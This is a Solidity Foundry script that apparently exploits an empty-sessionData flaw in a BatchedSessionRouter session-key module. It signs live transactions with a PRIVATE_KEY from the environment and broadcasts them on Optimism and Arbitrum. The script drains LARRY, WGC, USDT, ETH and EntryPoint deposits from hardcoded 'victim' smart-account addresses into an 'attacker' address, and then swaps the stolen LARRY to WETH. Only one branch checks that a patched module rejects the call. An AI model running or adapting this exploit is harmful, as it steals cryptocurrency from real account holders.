// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function envUint(string calldata) external view returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function addr(uint256) external view returns (address);
    function sign(uint256 privateKey, bytes32 digest) external returns (uint8 v, bytes32 r, bytes32 s);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}
interface IEntryPoint {
    struct UserOperation {
        address sender;
        uint256 nonce;
        bytes initCode;
        bytes callData;
        uint256 callGasLimit;
        uint256 verificationGasLimit;
        uint256 preVerificationGas;
        uint256 maxFeePerGas;
        uint256 maxPriorityFeePerGas;
        bytes paymasterAndData;
        bytes signature;
    }
    function handleOps(UserOperation[] calldata ops, address payable beneficiary) external;
    function getNonce(address sender, uint192 key) external view returns (uint256);
    function getUserOpHash(UserOperation calldata userOp) external view returns (bytes32);
    function balanceOf(address) external view returns (uint256);
}
interface IUniswapV2Pair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

/// @title EX-229 Rage Trade BatchedSessionRouter empty-sessionData action broadcaster
/// @notice Reads PRIVATE_KEY and ACTION from env. Never prints the key.
///         ACTION: op_old_larry (single), op_old_larry_all (5 accounts), op_rage
///         (USDT+1 wei ETH+EP deposit), arb_rage_ep (Arbitrum EP dust),
///         control_patched (must revert/reject), unwind_larry (sell all LARRY to WETH).
contract RageActions {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant ENTRYPOINT = 0x5FF137D4b0FDCD49DcA30c7CF57E578a026d2789;
    address constant OLD_BSR = 0x000008dA71757C0E1D83CE56c823e25Aa49bC058;
    address constant RAGE_BSR = 0x9dE1e01dC0f041FF1bB3F01a0a21BCB7459fFdC5;
    address constant PATCHED_BSR = 0x00000D09967410f8C76752A104c9848b57ebba55;
    address constant LARRY = 0xad984fBd3Fb10d0B47D561bE7295685aF726fDb3;
    address constant WGC = 0x67631FF69130ea1a6c4feaA4A0Abf0a1E0148be7;
    address constant USDT = 0x94b008aA00579c1307B0EF2c499aD98a8ce58e58;
    address constant LARRY_PAIR = 0x3D0159b767F4C8BDA37118c27F79582ca272E470;
    address constant V_47021 = 0x47021B60E0Fc9eD371D0e2Eb531501C3a4458491;
    address constant V_F543 = 0xf5433b068A87141C5e214931288942B2Ceb212b0;
    address constant V_6730 = 0x6730d6e14be44b169f5432454f10089522280f91;
    address constant V_E471 = 0xe4718282022518A2499dD73Fc767654095F198A5;
    address constant V_FC8D = 0xfC8DEE0E29a9A4bb39AF7029C0b30Dfe4cfD84a4;
    address constant V_53EDE = 0x53edE8649C8bc7B1c702C97Cd42869d84Ee009B5;

    struct SessionData {
        uint48 validUntil;
        uint48 validAfter;
        address sessionValidationModule;
        bytes sessionKeyData;
        bytes32[] merkleProof;
        bytes callSpecificData;
    }

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        string memory action = vm.envString("ACTION");
        if (_eq(action, "op_old_larry")) {
            require(block.chainid == 10, "Optimism only");
            _drainOld(attacker, V_47021);
        } else if (_eq(action, "op_old_larry_all")) {
            require(block.chainid == 10, "Optimism only");
            _drainOld(attacker, V_47021);
            _drainOld(attacker, V_F543);
            _drainOld(attacker, V_6730);
            _drainOld(attacker, V_E471);
            _drainOld(attacker, V_FC8D);
        } else if (_eq(action, "op_rage")) {
            require(block.chainid == 10, "Optimism only");
            uint256 ep = IEntryPoint(ENTRYPOINT).balanceOf(V_53EDE);
            uint256 ethBal = V_53EDE.balance;
            address[] memory dest = new address[](3);
            uint256[] memory vals = new uint256[](3);
            bytes[] memory funcs = new bytes[](3);
            dest[0] = USDT; funcs[0] = abi.encodeWithSelector(IERC20.transfer.selector, attacker, IERC20(USDT).balanceOf(V_53EDE));
            dest[1] = attacker; vals[1] = ethBal; funcs[1] = "";
            dest[2] = ENTRYPOINT; funcs[2] = abi.encodeWithSignature("withdrawTo(address,uint256)", payable(attacker), ep);
            vm.startBroadcast(pk);
            _handleOps(V_53EDE, RAGE_BSR, dest, vals, funcs, attacker);
            vm.stopBroadcast();
        } else if (_eq(action, "arb_rage_ep")) {
            require(block.chainid == 42161, "Arbitrum only");
            uint256 ep = IEntryPoint(ENTRYPOINT).balanceOf(V_53EDE);
            address[] memory dest = new address[](1);
            uint256[] memory vals = new uint256[](1);
            bytes[] memory funcs = new bytes[](1);
            dest[0] = ENTRYPOINT; funcs[0] = abi.encodeWithSignature("withdrawTo(address,uint256)", payable(attacker), ep);
            vm.startBroadcast(pk);
            _handleOps(V_53EDE, RAGE_BSR, dest, vals, funcs, attacker);
            vm.stopBroadcast();
        } else if (_eq(action, "control_patched")) {
            require(block.chainid == 10, "Optimism only");
            address[] memory dest = new address[](1);
            uint256[] memory vals = new uint256[](1);
            bytes[] memory funcs = new bytes[](1);
            dest[0] = address(0xBEEF);
            // direct call: patched module rejects
            (bool ok, ) = PATCHED_BSR.call(_validateCalldata(_buildUserOp(address(0xdEaD), PATCHED_BSR, dest, vals, funcs), bytes32(uint256(1))));
            require(!ok, "patched BSR unexpectedly accepted");
        } else if (_eq(action, "unwind_larry")) {
            require(block.chainid == 10, "Optimism only");
            uint256 bal = IERC20(LARRY).balanceOf(attacker);
            require(bal > 0, "no LARRY");
            (uint112 r0, uint112 r1, ) = IUniswapV2Pair(LARRY_PAIR).getReserves();
            uint256 out = (bal * 9975 * uint256(r0)) / (uint256(r1) * 10000 + bal * 9975);
            vm.startBroadcast(pk);
            IERC20(LARRY).transfer(LARRY_PAIR, bal);
            IUniswapV2Pair(LARRY_PAIR).swap(out, 0, attacker, new bytes(0));
            vm.stopBroadcast();
        } else {
            revert("unknown ACTION");
        }
    }

    function _drainOld(address attacker, address victim) internal {
        uint256 l = IERC20(LARRY).balanceOf(victim);
        uint256 w = IERC20(WGC).balanceOf(victim);
        uint256 count = (l > 0 ? 1 : 0) + (w > 0 ? 1 : 0);
        require(count > 0, "no target tokens");
        address[] memory dest = new address[](count);
        uint256[] memory vals = new uint256[](count);
        bytes[] memory funcs = new bytes[](count);
        uint256 k;
        if (l > 0) { dest[k] = LARRY; funcs[k] = abi.encodeWithSelector(IERC20.transfer.selector, attacker, l); k++; }
        if (w > 0) { dest[k] = WGC; funcs[k] = abi.encodeWithSelector(IERC20.transfer.selector, attacker, w); k++; }
        vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
        _handleOps(victim, OLD_BSR, dest, vals, funcs, attacker);
        vm.stopBroadcast();
    }

    function _handleOps(address victim, address module, address[] memory dest, uint256[] memory vals, bytes[] memory funcs, address attacker) internal {
        IEntryPoint.UserOperation memory op = _buildUserOp(victim, module, dest, vals, funcs);
        IEntryPoint.UserOperation[] memory ops = new IEntryPoint.UserOperation[](1);
        ops[0] = op;
        IEntryPoint(ENTRYPOINT).handleOps(ops, payable(attacker));
    }

    function _buildUserOp(address victim, address module, address[] memory dest, uint256[] memory vals, bytes[] memory funcs)
        internal returns (IEntryPoint.UserOperation memory op)
    {
        bytes memory callData = abi.encodeWithSelector(0x47e1da2a, dest, vals, funcs);
        op = IEntryPoint.UserOperation({
            sender: victim,
            nonce: IEntryPoint(ENTRYPOINT).getNonce(victim, 0),
            initCode: "",
            callData: callData,
            callGasLimit: 1000000,
            verificationGasLimit: 1000000,
            preVerificationGas: 50000,
            maxFeePerGas: 0,
            maxPriorityFeePerGas: 0,
            paymasterAndData: "",
            signature: ""
        });
        bytes32 userOpHash = IEntryPoint(ENTRYPOINT).getUserOpHash(op);
        bytes32 digest = keccak256(abi.encodePacked(userOpHash, address(0)));
        bytes32 ethSigned = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", digest));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, ethSigned);
        bytes memory sig = abi.encodePacked(r, s, v);
        SessionData[] memory sd = new SessionData[](0);
        bytes memory moduleSig = abi.encode(address(0), sd, sig);
        op.signature = abi.encode(moduleSig, module);
    }

    function _validateCalldata(IEntryPoint.UserOperation memory op, bytes32 hash) internal pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "validateUserOp((address,uint256,bytes,bytes,uint256,uint256,uint256,uint256,uint256,bytes,bytes),bytes32)", op, hash);
    }

    function _eq(string memory a, string memory b) internal pure returns (bool) {
        return keccak256(bytes(a)) == keccak256(bytes(b));
    }
}
